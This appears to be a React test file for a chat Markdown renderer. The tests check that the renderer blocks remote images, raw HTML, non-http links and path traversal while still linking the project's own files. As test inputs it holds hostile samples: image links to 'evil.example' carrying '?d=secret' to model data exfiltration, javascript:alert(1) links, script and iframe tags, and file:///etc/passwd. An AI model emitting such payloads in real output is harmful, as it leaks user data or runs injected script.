import { cleanup, fireEvent, render, screen, within } from "@testing-library/react";
import { afterEach, describe, expect, test } from "vitest";
import { ChatMarkdown, chatUrl, imageTarget } from "./ChatMarkdown";
import { type ChatFiles, ChatFilesProvider } from "./FileLinks";
import { ImageViewerProvider } from "./ImageViewer";

afterEach(cleanup);

function draw(text: string): HTMLElement {
	return render(<ChatMarkdown text={text} />).container;
}

test("no form of image is ever drawn, so nothing loads from another host", () => {
	const view = draw(
		[
			"![leak](https://evil.example/x.png?d=secret)",
			"![ref][r]",
			"[r]: https://evil.example/r.png",
			'<img src="https://evil.example/tag.png">',
			"[![nested](https://evil.example/n.png)](https://example.com)",
		].join("\n\n"),
	);
	expect(view.querySelector("img")).toBeNull();
	expect(view.textContent).toContain("Remote image not shown: evil.example");
});

test("raw HTML is never turned into elements", () => {
	const view = draw(
		'Hello <b>bold</b> <script>alert(1)</script><iframe src="https://x"></iframe>',
	);
	expect(view.querySelector("b, script, iframe")).toBeNull();
});

test("links open in a new tab, without the opener or a referrer", () => {
	draw("See [the docs](https://example.com/docs).");
	const link = screen.getByRole("link", { name: "the docs" });
	expect(link.getAttribute("href")).toBe("https://example.com/docs");
	expect(link.getAttribute("target")).toBe("_blank");
	expect(link.getAttribute("rel")).toBe("noopener noreferrer");
});

test("a link that is not http or https is only text", () => {
	const view = draw(
		"[run](javascript:alert(1)) [file](file:///etc/passwd) <command:workbench> [rel](./a.md)",
	);
	expect(view.querySelector("a")).toBeNull();
	expect(view.textContent).toContain("run");
	expect(chatUrl("mailto:a@b")).toBe("");
	expect(chatUrl("HTTPS://example.com")).toBe("HTTPS://example.com");
});

test("Markdown renders: lists, code and tables", () => {
	const view = draw(
		"- one\n- two\n\n```ts\nconst x = 1;\n```\n\n| a | b |\n|---|---|\n| 1 | 2 |",
	);
	expect(view.querySelectorAll("li")).toHaveLength(2);
	expect(view.querySelector("pre")?.getAttribute("tabindex")).toBe("0");
	expect(view.querySelector("table")).not.toBeNull();
});

test("a code block's scrolling box is named by its language label, or just code", () => {
	draw("```python\nx = 1\n```\n\n```rust\nfn main() {}\n```\n\n```\nplain\n```");
	expect(screen.getByRole("group", { name: "Python code" }).tagName).toBe("PRE");
	expect(screen.getByRole("group", { name: "rust code" }).tabIndex).toBe(0);
	expect(screen.getByRole("group", { name: "code" }).textContent).toBe("plain\n");
});

// SPEC.md §24.1: a reply shows the student's own png, jpeg, gif or webp
// files and names every other image instead of loading it.
describe("images in a reply", () => {
	function drawInChat(text: string): HTMLElement {
		return render(
			<ImageViewerProvider workspaceId="w1" projectId="p1">
				<ChatMarkdown text={text} />
			</ImageViewerProvider>,
		).container;
	}

	test("the target rules: local images only, remote ones named", () => {
		expect(imageTarget(".portikus/images/home.png")).toEqual({
			kind: "local",
			path: ".portikus/images/home.png",
		});
		expect(imageTarget("./shot.JPG")).toEqual({ kind: "local", path: "shot.JPG" });
		expect(imageTarget("/home/student/portfolio-screenshot.png")).toEqual({
			kind: "local",
			path: "/home/student/portfolio-screenshot.png",
		});
		expect(imageTarget("file:///home/student/a%20b.webp")).toEqual({
			kind: "local",
			path: "/home/student/a b.webp",
		});
		expect(imageTarget("https://evil.example/x.png?d=1")).toEqual({
			kind: "remote",
			host: "evil.example",
		});
		expect(imageTarget("data:image/png;base64,AAAA")).toEqual({
			kind: "remote",
			host: "data URL",
		});
		for (const refused of [
			"logo.svg",
			"notes.txt",
			"../outside.png",
			"/home/student/../../etc/x.png",
			"javascript:alert(1)",
			"",
		]) {
			expect(imageTarget(refused), refused).toEqual({ kind: "missing" });
		}
	});

	test("a local image loads from the image route and opens in the viewer", async () => {
		const view = drawInChat(
			"Here it is: ![Portfolio screenshot](.portikus/images/home.png)",
		);
		const image = screen.getByRole("img", { name: "Portfolio screenshot" });
		expect(image.getAttribute("src")).toBe(
			"/workspaces/w1/projects/p1/image?path=.portikus%2Fimages%2Fhome.png",
		);
		expect(view.textContent).not.toContain("!");
		fireEvent.click(
			screen.getByRole("button", { name: "View image Portfolio screenshot" }),
		);
		const dialog = await screen.findByRole("dialog", { name: "home.png" });
		expect(
			within(dialog).getByRole("img", { name: "Portfolio screenshot" }),
		).toBeTruthy();
	});

	test("a remote or data: image is named, never loaded", () => {
		const view = drawInChat(
			"![leak](https://evil.example/x.png?d=secret)\n\n![inline](data:image/png;base64,AAAA)",
		);
		expect(view.querySelector("img")).toBeNull();
		expect(view.textContent).toContain("Remote image not shown: evil.example");
		expect(view.textContent).toContain("Remote image not shown: data URL");
		expect(view.textContent).not.toContain("!leak");
	});

	test("an SVG, a non-image, an outside path and a missing file say not found", () => {
		const view = drawInChat(
			"![a](logo.svg) ![b](notes.txt) ![c](../outside.png) ![d](gone.png)",
		);
		expect(view.textContent).toContain("Image not found: logo.svg");
		expect(view.textContent).toContain("Image not found: notes.txt");
		expect(view.textContent).toContain("Image not found: ../outside.png");
		// The route refuses a missing file, and the image's error shows the note.
		fireEvent.error(screen.getByRole("img", { name: "d" }));
		expect(view.textContent).toContain("Image not found: gone.png");
		expect(view.querySelectorAll("img")).toHaveLength(0);
	});

	test("an image with no alt text is named by its file", () => {
		drawInChat("![](.portikus/images/home.png)");
		expect(screen.getByRole("button", { name: "View image home.png" })).toBeTruthy();
	});
});

// Code is shown, and copied, exactly as written: image and link syntax in it is text.
test("image and link syntax inside code is left as written", () => {
	const fence = "![logo](logo.png)\n[run](javascript:alert(1))\n<img src=x>";
	const view = draw(
		`Use \`![logo](logo.png)\` in your README.\n\n\`\`\`md\n${fence}\n\`\`\``,
	);
	expect(view.querySelector("p code")?.textContent).toBe("![logo](logo.png)");
	expect(view.querySelector("pre")?.textContent).toBe(`${fence}\n`);
	expect(view.querySelectorAll("a, img")).toHaveLength(0);
	expect(
		screen.getAllByRole("button").map((button) => button.getAttribute("aria-label")),
	).toEqual(["Copy code"]);
});

describe("file names in a reply", () => {
	const ROOT = "/home/student/projects/site";
	function reply(text: string, files = true) {
		const opened: { path: string; line?: number; changed: boolean }[] = [];
		const value: ChatFiles = {
			slug: "site",
			known: {
				files: new Set(["src/main.ts", "index.html", "lib/util.ts"]),
				changed: new Set(["lib/util.ts"]),
			},
			open: (ref, changed) => opened.push({ ...ref, changed }),
		};
		const view = render(
			<ChatFilesProvider value={value}>
				<ChatMarkdown text={text} files={files} />
			</ChatFilesProvider>,
		).container;
		return { view, opened };
	}

	test("a project file in inline code or prose opens, named by what it does", () => {
		const { opened } = reply(
			`I changed \`src/main.ts\` and ${ROOT}/index.html, then \`./lib/util.ts\`.`,
		);
		fireEvent.click(screen.getByRole("button", { name: "Open src/main.ts" }));
		fireEvent.click(screen.getByRole("button", { name: `Open ${ROOT}/index.html` }));
		fireEvent.click(screen.getByRole("button", { name: "Open ./lib/util.ts" }));
		expect(opened).toEqual([
			{ path: "src/main.ts", changed: false },
			{ path: "index.html", changed: false },
			{ path: "lib/util.ts", changed: true },
		]);
		// The code keeps its look inside the button.
		expect(
			screen.getByRole("button", { name: "Open src/main.ts" }).querySelector("code"),
		).not.toBeNull();
	});

	test("path:line opens the file at that line", () => {
		const { opened } = reply("The bug is at `src/main.ts:42` and index.html:3.");
		fireEvent.click(screen.getByRole("button", { name: "Open src/main.ts:42" }));
		fireEvent.click(screen.getByRole("button", { name: "Open index.html:3" }));
		expect(opened).toEqual([
			{ path: "src/main.ts", line: 42, changed: false },
			{ path: "index.html", line: 3, changed: false },
		]);
	});

	test("names that are not project files stay plain text", () => {
		const { view } = reply(
			[
				"See `missing.ts`, `~/.claude/plans/plan.md`, `/etc/hosts`, `../src/main.ts`,",
				"`npm run dev`, e.g. node.js, and [src/main.ts](https://example.com).",
			].join(" "),
		);
		expect(view.querySelector("button")).toBeNull();
		expect(view.textContent).toContain("~/.claude/plans/plan.md");
		expect(screen.getByRole("link", { name: "src/main.ts" })).toBeTruthy();
	});

	test("a code block is left as written: it is code to read and copy", () => {
		const { view } = reply(
			"```\nsrc/main.ts\n```\n\n```ts\nimport './index.html';\n```",
		);
		expect(within(view).queryByRole("button", { name: /^Open/ })).toBeNull();
	});

	test("only replies link files, and nothing links outside a work area", () => {
		expect(reply("`src/main.ts`", false).view.querySelector("button")).toBeNull();
		cleanup();
		const view = draw("`src/main.ts` and index.html");
		expect(view.querySelector("button")).toBeNull();
		expect(view.querySelector("code")?.textContent).toBe("src/main.ts");
	});

	test("raw HTML around a file name is still only text", () => {
		const { view } = reply(
			'<b onclick="x">`src/main.ts`</b> <span data-chat-file="index.html">x</span>',
		);
		expect(view.querySelector("b, span[data-chat-file]")).toBeNull();
		expect(screen.queryByRole("button", { name: "Open index.html" })).toBeNull();
	});
});
